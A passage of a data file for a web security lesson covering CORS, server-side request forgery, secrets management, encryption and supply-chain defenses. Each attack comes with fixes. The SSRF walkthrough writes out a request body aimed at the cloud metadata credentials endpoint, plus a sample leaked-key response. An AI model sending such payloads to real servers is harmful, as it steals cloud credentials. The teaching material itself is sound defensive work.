        groups: [{ id: 'browser', label: 'Rohan’s browser', x: 30, y: 30, w: 240, h: 310 }],
        steps: [
          {
            title: 'The frontend calls the API',
            caption: 'A script on `app.example.com` wants to change an order with a `PUT` and a JSON body. The API is on a different origin, and a form could not send this request. So the browser must ask permission first.',
            focus: ['app'],
            nodeState: { app: { tone: 'busy', badge: 'fetch() called' } },
            inspect: [{ label: 'Frontend code', content: corsFetch }],
          },
          {
            title: 'The browser sends a preflight',
            caption: 'Before sending the `PUT`, the browser sends an `OPTIONS` request. It says which origin is asking, and which method and headers the real request will use.',
            focus: ['app', 'api'],
            activeEdges: ['a-api'],
            packets: [{ path: ['app', 'api'], label: 'OPTIONS preflight' }],
            inspect: [
              {
                label: 'Preflight request',
                content: 'OPTIONS /orders/7 HTTP/1.1\nHost: api.example.com\nOrigin: https://app.example.com\nAccess-Control-Request-Method: PUT\nAccess-Control-Request-Headers: content-type',
              },
            ],
          },
          {
            title: 'The API allows this origin',
            caption: 'The API finds `https://app.example.com` on its allowlist and answers with CORS headers. The browser may cache this answer for `Max-Age` seconds, so it doesn’t ask before every call.',
            focus: ['app', 'api'],
            activeEdges: ['a-api'],
            nodeState: { api: { tone: 'ok', badge: 'origin allowed' } },
            packets: [{ path: ['api', 'app'], label: '204 + CORS', tone: 'response' }],
            inspect: [
              {
                label: 'Preflight response',
                content: 'HTTP/1.1 204 No Content\nAccess-Control-Allow-Origin: https://app.example.com\nAccess-Control-Allow-Methods: GET, PUT, DELETE\nAccess-Control-Allow-Headers: Content-Type\nAccess-Control-Allow-Credentials: true\nAccess-Control-Max-Age: 600\nVary: Origin',
              },
            ],
          },
          {
            title: 'The real request is sent',
            caption: 'The answer covers this origin, method and header, so the browser sends the `PUT`. These two origins are the same **site**, so even a `SameSite=Lax` cookie goes along.',
            focus: ['app', 'api'],
            activeEdges: ['a-api'],
            packets: [{ path: ['app', 'api'], label: 'PUT /orders/7' }],
            inspect: [
              {
                label: 'Actual request',
                content: 'PUT /orders/7 HTTP/1.1\nHost: api.example.com\nOrigin: https://app.example.com\nCookie: session=Vt3mQ8xL2pR7kW9z\nContent-Type: application/json\n\n{"status":"cancelled"}',
              },
            ],
          },
          {
            title: 'The script may read the response',
            caption: 'The API checks the session and the user’s permissions as usual, then responds. The response repeats the CORS headers, so the browser hands it to the script.',
            focus: ['app', 'api'],
            activeEdges: ['a-api'],
            nodeState: { app: { tone: 'ok', badge: 'response read' } },
            packets: [{ path: ['api', 'app'], label: '200 OK', tone: 'response' }],
            inspect: [
              {
                label: 'Response',
                content: 'HTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://app.example.com\nAccess-Control-Allow-Credentials: true\nVary: Origin\nContent-Type: application/json\n\n{"id":7,"status":"cancelled"}',
              },
            ],
          },
          {
            title: 'Another site tries the same call',
            caption: 'A script on `evil.example`, open in another tab, makes the same `fetch` call. The browser sends a preflight with that page’s true origin. The script can’t change this header.',
            focus: ['evil', 'api'],
            activeEdges: ['e-api'],
            packets: [{ path: ['evil', 'api'], label: 'OPTIONS preflight' }],
            inspect: [
              {
                label: 'Preflight request',
                content: 'OPTIONS /orders/7 HTTP/1.1\nHost: api.example.com\nOrigin: https://evil.example\nAccess-Control-Request-Method: PUT\nAccess-Control-Request-Headers: content-type',
              },
            ],
          },
          {
            title: 'Not on the list: the browser stops',
            caption: 'The API’s answer has no CORS headers for this origin. The browser never sends the real `PUT`, and the script only gets a network error.',
            focus: ['evil', 'api'],
            activeEdges: ['e-api'],
            nodeState: { evil: { tone: 'error', badge: 'blocked' }, api: { badge: 'not allowed' } },
            packets: [{ path: ['api', 'evil'], label: '204, no CORS', tone: 'error' }],
            inspect: [
              { label: 'Preflight response', content: 'HTTP/1.1 204 No Content\n(no Access-Control-Allow-Origin header)' },
              { label: 'Chrome console (shortened)', content: 'Access to fetch at \'https://api.example.com/orders/7\'\nfrom origin \'https://evil.example\' has been blocked\nby CORS policy: Response to preflight request\ndoesn\'t pass access control check: …' },
            ],
          },
        ],
      },
    },
    {
      kind: 'text',
      text: 'The classic CORS mistake is to copy whatever `Origin` the request sent into `Access-Control-Allow-Origin`, together with `Access-Control-Allow-Credentials: true`. It looks convenient, because every frontend just works. But it allows **every** origin to read responses made with the user’s cookies. If the session cookie is sent cross-site, for example with `SameSite=None`, any website the user visits can read their private data from your API.',
    },
    {
      kind: 'code',
      language: 'ts',
      caption: 'Reflecting any origin with credentials, and the allowlist fix.',
      code: corsMisconfig,
    },
    {
      kind: 'list',
      items: [
        '**Match exact origins.** A check like "ends with `example.com`" also accepts `https://evilexample.com`. A check like "contains `example.com`" accepts `https://example.com.evil.example`.',
        '**Don’t allow the origin `null`.** Some pages, such as sandboxed frames, send `Origin: null`, and an attacker can create one.',
        '**`Access-Control-Allow-Origin: *` cannot be combined with credentials.** Browsers refuse it. For truly public data that needs no login, `*` without credentials is fine.',
      ],
    },
    {
      kind: 'think',
      question: 'A teammate says: "We don’t need CSRF tokens, because our API only allows our own origin in CORS." Are they right?',
      answer: 'No. CORS decides whether a script may **read** a response, and when a preflight is needed. A plain HTML form posting `application/x-www-form-urlencoded` is a simple request. It needs no preflight, so the browser sends it, with cookies, whatever the CORS headers say. The forged transfer happens, and the attacker just can’t read the reply. CSRF needs its own defenses: `SameSite` cookies, CSRF tokens and `Origin` checks.',
    },
    {
      kind: 'text',
      text: '**CORS decides which pages may read a response. It never decides who may send a request.**',
    },
    { kind: 'heading', text: 'Server-side request forgery (SSRF)' },
    {
      kind: 'text',
      text: 'Paste a news link into a chat app, and a neat preview appears: the headline, a picture, a line of text. To make it, the chat server fetched that URL for you. Many features work like this: link previews, "import from URL", webhooks that call a URL the customer registered, and image or PDF generators.\n\nNow imagine pasting an address that only the server itself can reach. The server fetches it, and shows you what came back. That’s **server-side request forgery** (SSRF): your server becomes the attacker’s errand runner, inside your own building.\n\nYour server sits inside your private network, so it can reach things the internet can’t. That includes internal admin tools, databases and the cloud **metadata service**. On AWS and other large clouds, every VM can ask a fixed internal address, `169.254.169.254`, about itself. Among other things, it can return temporary credentials for the cloud permissions assigned to that VM.',
    },
    {
      kind: 'diagram',
      diagram: {
        title: 'A link preview that fetches too much',
        width: 800,
        height: 420,
        nodes: [sClient, sApp, sPublic, sAdmin, sMeta],
        edges: [
          { id: 'c-app', from: 'client', to: 'app' },
          { id: 'app-pub', from: 'app', to: 'public' },
          { id: 'app-admin', from: 'app', to: 'admin' },
          { id: 'app-meta', from: 'app', to: 'meta' },
        ],
        groups: [{ id: 'cloud', label: 'Cloud private network', x: 240, y: 160, w: 545, h: 240 }],
        steps: [
          {
            title: 'A user pastes a link',
            caption: 'A user pastes a news link into the chat. The app asks its server for a preview: the page’s title and image.',
            focus: ['client', 'app'],
            activeEdges: ['c-app'],
            packets: [{ path: ['client', 'app'], label: 'preview this URL' }],
            inspect: [{ label: 'HTTP request', content: 'POST /api/link-preview HTTP/1.1\nHost: chat.example.com\nContent-Type: application/json\n\n{"url": "https://news.example.org/story/123"}' }],
          },
          {
            title: 'The server fetches the page',
            caption: 'The server downloads the page, pulls out the title and sends back the preview. This is the feature working as designed.',
            focus: ['client', 'app', 'public'],
            activeEdges: ['app-pub', 'c-app'],
            packets: [
              { path: ['app', 'public'], label: 'GET /story/123' },
              { path: ['public', 'app'], label: '200 OK (HTML)', tone: 'response', delay: 1 },
              { path: ['app', 'client'], label: 'title + image', tone: 'response', delay: 2 },
            ],
          },
          {
            title: 'The attacker pastes an internal address',
            caption: 'Now an attacker pastes the metadata address. The server doesn’t check where the URL points.',
            focus: ['client', 'app'],
            activeEdges: ['c-app'],
            nodeState: { client: { tone: 'warn', badge: 'attacker' } },
            packets: [{ path: ['client', 'app'], label: 'preview this URL' }],
            inspect: [{ label: 'Request body', content: '{"url": "http://169.254.169.254/latest/\n          meta-data/iam/security-credentials/"}' }],
          },
          {
            title: 'The server asks the metadata service',
            caption: 'From inside the cloud, the address works. In its older version 1 mode, the metadata service answers any plain `GET`. It replies with the name of the VM’s role, and the preview shows it to the attacker.',
            focus: ['client', 'app', 'meta'],
            activeEdges: ['app-meta', 'c-app'],
            nodeState: { meta: { tone: 'warn', badge: 'answers GET' } },
            packets: [
              { path: ['app', 'meta'], label: 'GET credentials/' },
              { path: ['meta', 'app'], label: 'chat-server-role', tone: 'data', delay: 1 },
              { path: ['app', 'client'], label: 'preview', tone: 'error', delay: 2 },
            ],
          },
          {
            title: 'The credentials leak',
            caption: 'One more request, with the role name added to the URL, returns working cloud credentials. The attacker can now use them from anywhere, with every permission that role has.',
            focus: ['client', 'app', 'meta'],
            activeEdges: ['app-meta', 'c-app'],
            nodeState: { client: { tone: 'error', badge: 'has cloud keys' }, meta: { tone: 'error' } },
            packets: [
              { path: ['app', 'meta'], label: 'GET …/role' },
              { path: ['meta', 'app'], label: 'credentials', tone: 'error', delay: 1 },
              { path: ['app', 'client'], label: 'credentials', tone: 'error', delay: 2 },
            ],
            inspect: [
              {
                label: 'Leaked response (shortened)',
                content: '{\n  "Code": "Success",\n  "Type": "AWS-HMAC",\n  "AccessKeyId": "ASIAEXAMPLE7QX2",\n  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG…",\n  "Token": "IQoJb3JpZ2luX2VjE…",\n  "Expiration": "2026-11-30T18:04:51Z"\n}',
              },
            ],
          },
          {
            title: 'The same trick reaches internal tools',
            caption: 'The admin API has no login, because "only internal machines can reach it". The chat server is an internal machine, so the attacker can read it through previews too.',
            focus: ['client', 'app', 'admin'],
            activeEdges: ['app-admin', 'c-app'],
            nodeState: { admin: { tone: 'error', badge: 'no login' } },
            packets: [
              { path: ['client', 'app'], label: 'http://10.0.3.7/' },
              { path: ['app', 'admin'], label: 'GET /admin/users', tone: 'error', delay: 1 },
              { path: ['admin', 'app'], label: 'user list', tone: 'error', delay: 2 },
              { path: ['app', 'client'], label: 'preview', tone: 'error', delay: 3 },
            ],
          },
          {
            title: 'Fix 1: check where the URL really points',
            caption: 'The server resolves the name and checks every address it gets. It refuses loopback, private and link-local addresses. Link-local is the `169.254.x.x` range, which holds the metadata address. Then it connects only to the address it checked. It also doesn’t follow redirects. An allowlist of known hosts is even better, when the feature allows one.',
            focus: ['client', 'app'],
            activeEdges: ['c-app'],
            nodeState: { app: { tone: 'ok', badge: 'URL refused' } },
            packets: [
              { path: ['client', 'app'], label: 'preview this URL' },
              { path: ['app', 'client'], label: '400 Bad Request', tone: 'error', delay: 1 },
            ],
            inspect: [
              {
                label: 'Destination check (pseudocode)',
                content: 'url = parse(input)          # http or https only\nips = resolve(url.host)     # check every address\nfor ip in ips:\n  if loopback (127/8), private (10/8,\n     172.16/12, 192.168/16) or link-local\n     (169.254/16): reject\nconnect only to the checked IP\ndo not follow redirects',
              },
            ],
          },
          {
            title: 'Fix 2: layers behind the check',
            caption: 'If the check is ever bypassed, more layers hold. With IMDSv2 (version 2 of the metadata service) required, the service refuses plain `GET`s. It needs a token that is first obtained with a `PUT`, which a typical SSRF bug cannot send. Network rules stop the chat server from reaching the admin API at all.',
            focus: ['app', 'meta', 'admin'],
            activeEdges: ['app-meta'],
            nodeState: { meta: { tone: 'ok', badge: '401 no token' }, admin: { tone: 'ok', badge: 'blocked' } },
            packets: [
              { path: ['app', 'meta'], label: 'GET credentials/' },
              { path: ['meta', 'app'], label: '401', tone: 'error', delay: 1 },
            ],
            inspect: [
              {
                label: 'Metadata request without a token',
                content: 'GET /latest/meta-data/iam/security-credentials/\nHost: 169.254.169.254\n(no X-aws-ec2-metadata-token header)\n\nHTTP/1.1 401 Unauthorized',
              },
              { label: 'Egress rule for the chat server', content: 'allow  tcp 443, 80  to the internet\ndeny   10.0.0.0/8, 169.254.0.0/16' },
            ],
          },
        ],
      },
    },
    {
      kind: 'list',
      items: [
        '**Allowlist destinations** when the feature allows it, and build the request yourself from the approved entry.',
        '**Otherwise check the resolved address**, not just the name, and connect to the address you checked. OWASP notes that "Domain allowlisting alone does not prevent DNS rebinding". In DNS rebinding, a name points to a safe address when you check it and an internal one when you connect.',
        '**Turn off redirects**, or check every hop, so a safe URL can’t bounce the request inward.',
        '**Restrict outbound traffic** from services that fetch URLs. Better still, run URL fetching in a separate, isolated service that can reach nothing internal.',
        '**Require authentication on internal services.** "Only reachable from inside" isn’t a defense, because SSRF puts the attacker inside. It’s a lock on every door again, not just the gate.',
      ],
    },
    {
      kind: 'callout',
      tone: 'real-world',
      title: 'How AWS hardened the metadata service',
      text: 'AWS’s [EC2 documentation](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html) explains that IMDSv2 "uses session-oriented requests". A `PUT` request returns a token, and the token must be sent in later requests. When token use is set to required, requests without a valid token get `401 Unauthorized`. AWS also rejects these `PUT` requests if they carry an `X-Forwarded-For` header, which proxies usually add. By default, the response to the `PUT` may travel only one network hop, which keeps the token from being relayed further. OWASP’s SSRF cheat sheet recommends that AWS users "migrate to IMDSv2 and disable old IMDSv1."',
    },
    { kind: 'heading', text: 'Secrets management' },
    {
      kind: 'text',
      text: 'Your system runs on secrets: database passwords, API keys for payment and SMS providers, and private keys for signing tokens. A leaked secret is a copied master key. The attacker needs no bug at all: whoever holds it simply logs in.',
    },
    {
      kind: 'list',
      items: [
        '**Never put secrets in code or in the repository.** Git keeps every old version, so a key committed once stays readable in the history. Keep secrets out of container images, logs and anything sent to the browser, too.',
        '**Store them in a secret manager**: a service that stores secrets encrypted, controls who may read each one, and logs every access. Examples are AWS Secrets Manager, Google Secret Manager, Azure Key Vault and HashiCorp Vault.',
        '**Give each service only its own secrets**, read at startup or at runtime using the service’s own identity. This is least privilege again.',
        '**Rotate secrets**, which means replacing them with new values on a schedule. OWASP: "regularly rotate secrets so that any stolen credentials will only work for a short time." Short-lived credentials that the platform issues automatically are better still.',
        '**Scan for leaks** before code is committed, and again in your [CI pipeline](lesson:ci-cd-and-environments): the automated checks that run on every change.',
        '**If a secret leaks, revoke and replace it at once.** Deleting the commit isn’t enough: the repository may already have been copied.',
      ],
    },
    {
      kind: 'code',
      language: 'ts',
      caption: 'Environment variables are common and far better than code. They can still leak through debug pages or crash logs, so some teams read secrets directly from the secret manager instead.',
      code: secretsCode,
    },
    { kind: 'heading', text: 'Encryption in transit and at rest' },
    {
      kind: 'text',
      text: 'Use HTTPS for every connection from the internet, and turn on HSTS so browsers never fall back to plain HTTP. Both are covered in [HTTPS and TLS](lesson:https-and-tls). Inside your network, encrypt traffic too, for example by re-encrypting after the [load balancer](lesson:load-balancers) and using TLS to the database. An attacker who gets into one machine shouldn’t be able to read everything passing by: that’s a lock on the inside doors too.\n\n**Encryption at rest** protects stored data: disks, databases, backups and object storage. The keys usually live in a **key management service** (KMS), a service that holds encryption keys and uses them on request, so keys never sit next to the data. Be honest about what this buys you. It protects against stolen disks and leaked backups. It doesn’t stop an attacker who gets in through your app, because the app decrypts data for anyone it serves.',
    },
    { kind: 'heading', text: 'Dependencies and the supply chain' },
    {
      kind: 'text',
      text: 'Most of the code you ship was written by other people: open-source libraries, their dependencies, base images and build tools. That chain is called your **software supply chain**. A flaw anywhere in it is a flaw in your product, and sometimes the flaw is deliberate, such as a malicious package or a hijacked maintainer account.',
    },
    {
      kind: 'list',
      items: [
        '**Pin exact versions with a lockfile**, a file that records the exact version of every dependency, such as `package-lock.json`. Builds are then repeatable, and nothing changes without review.',
        '**Scan dependencies** for known vulnerabilities, and use automated tools that open update requests when a fix is released.',
        '**Remove dependencies you don’t use.** Every package is code you have to trust.',
        '**Keep a software bill of materials (SBOM)**: a list of every component and version in each build. When the next big vulnerability is announced, you can answer "are we affected?" in minutes.',
        '**Pin container base images by digest**, the content hash from [Containers](lesson:containers-and-orchestration), so a changed image can’t slip in unnoticed.',
      ],
    },
    {
      kind: 'callout',
      tone: 'real-world',
      title: 'The OWASP Top 10:2025 and Log4Shell',
      text: 'The [OWASP Top 10](https://top10.owasp.org/2025) is a widely used list of the most serious web application risks. The 2025 edition keeps **Broken Access Control** at number one. OWASP reports that every application it tested had some form of it. Missing authorization checks, like the IDOR bug from the authentication lesson, belong here. SSRF is also listed under this category. **Software Supply Chain Failures** is number three. **Injection**, which in this list includes XSS, fell from third to fifth.\n\nOne supply-chain example the list names is Log4Shell, disclosed in December 2021. Its public vulnerability ID, or CVE number, is CVE-2021-44228. The US Cybersecurity and Infrastructure Security Agency (CISA) [described Log4j](https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-356a) as "a Java-based logging library used in a variety of consumer and enterprise services". A specially crafted request could make a vulnerable system run the attacker’s code. Events like this are where an SBOM pays off: it shows at once which services include the library.',
    },
    { kind: 'heading', text: 'Defense in depth, layer by layer' },
    {
      kind: 'text',
      text: 'Time to put the whole building together. No single control stops everything, so each layer of the system gets its own locks. One term in the table is new. A **web application firewall** (WAF) inspects HTTP requests at the edge and blocks ones that match known attack patterns. It’s a useful extra layer, never a substitute for fixing the code.',
    },
    {
      kind: 'table',
      columns: ['Layer', 'Defenses', 'Helps against'],
      rows: [
        ['Browser', 'Output encoding, CSP, `HttpOnly` + `Secure` + `SameSite` cookies, HSTS', 'XSS, CSRF, cookie theft, falling back to plain HTTP'],
        ['Edge (load balancer, gateway)', 'TLS, [rate limits](lesson:rate-limiting), request size limits, a WAF', 'Eavesdropping, password guessing, floods, known attack patterns'],
        ['Application', 'Parameterized queries, input validation, CSRF tokens, an exact CORS allowlist, URL checks for outbound fetches, authorization on every request', 'Injection, CSRF, CORS abuse, SSRF, access to other users’ data'],
        ['Data', 'Least-privilege database accounts, encryption at rest, tested backups', 'Damage from a breach, stolen disks or backups'],
        ['Network', 'Private networks, outbound rules, IMDSv2 required', 'SSRF reaching internal services, attackers hopping between machines'],
        ['Build and supply chain', 'Lockfiles, dependency and secret scanning, pinned image digests, an SBOM', 'Vulnerable or malicious packages, leaked keys'],
        ['Operations', 'A secret manager, rotation, security [logs and alerts](lesson:observability)', 'Long-lived stolen credentials, attacks nobody notices'],
      ],
    },
    {
      kind: 'think',
      question: 'An internal API, reachable only from the office network, returns `Access-Control-Allow-Origin: *` and uses no cookies or other login. "It’s internal and has no login, so CORS doesn’t matter." What’s the risk?',
      answer: 'Any website an employee visits can run a script in their browser, and that browser is inside the office network. Because of `*`, the script may call the internal API and read the responses, then send them to the attacker. The API’s data leaks through employees’ browsers. The fixes are to require authentication even on internal services, and to remove the `*` header, or replace it with an exact allowlist, so outside pages cannot read responses.',
    },
  ],
  takeaways: [
    'Never trust input, stack independent defenses, and give everything least privilege: an ID check at the gate, a lock on every door, and no master key for visitors.',
    'Stop **SQL injection** with parameterized queries for every value. Use an allowlist for parts like column names, and keep database accounts low-privileged.',
    'Stop **XSS** by encoding output for its context. Add CSP and `HttpOnly` cookies as backup layers, not replacements.',
    'Stop **CSRF** with `SameSite` cookies, CSRF tokens and `Origin` checks. Never change state with `GET`.',
    '**CORS** only relaxes the browser’s same-origin policy. Allow exact origins, never reflect any origin with credentials, and remember it protects nothing on the server.',
    'Stop **SSRF** by checking resolved destinations, restricting outbound traffic and hardening the metadata service. Keep **secrets** in a secret manager and rotate them.',
  ],
  explainIt:
    'I start from three rules: never trust input, layer defenses, and grant least privilege. For injection, every query is parameterized, so user text is always data. For XSS, all output is encoded by the template layer, with a strict Content-Security-Policy and HttpOnly cookies as backups. For CSRF, session cookies are SameSite=Lax and state-changing requests need a CSRF token. CORS only allows our own frontend origins, listed exactly, because CORS loosens browser rules rather than protecting the API. Any feature that fetches user URLs checks the resolved address, runs behind outbound rules, and the cloud metadata service requires IMDSv2. Secrets live in a secret manager and are rotated, and dependencies are pinned and scanned.',
  references: [
    {
      title: 'OWASP Top 10:2025',
      url: 'https://top10.owasp.org/2025',
      source: 'OWASP',
      note: 'The current list of the most serious web application risks, with prevention advice for each.',
    },
    {
      title: 'Cross Site Scripting Prevention - OWASP Cheat Sheet Series',
      url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html',
      source: 'OWASP',
      note: 'Context-specific output encoding, framework escape hatches and where CSP fits.',
    },
    {
      title: 'Cross-Site Request Forgery Prevention - OWASP Cheat Sheet Series',
      url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html',
      source: 'OWASP',
      note: 'Token patterns, SameSite cookies and Origin checks, and why XSS defeats them all.',
    },
    {
      title: 'Cross-Origin Resource Sharing (CORS)',
      url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS',
      source: 'MDN Web Docs',
      note: 'How preflights, simple requests and credentialed requests work, header by header.',
    },
    {
      title: 'Server Side Request Forgery Prevention - OWASP Cheat Sheet Series',
      url: 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html',
      source: 'OWASP',
      note: 'Allowlists, checking resolved addresses, DNS rebinding and protecting cloud metadata.',
    },
  ],
});
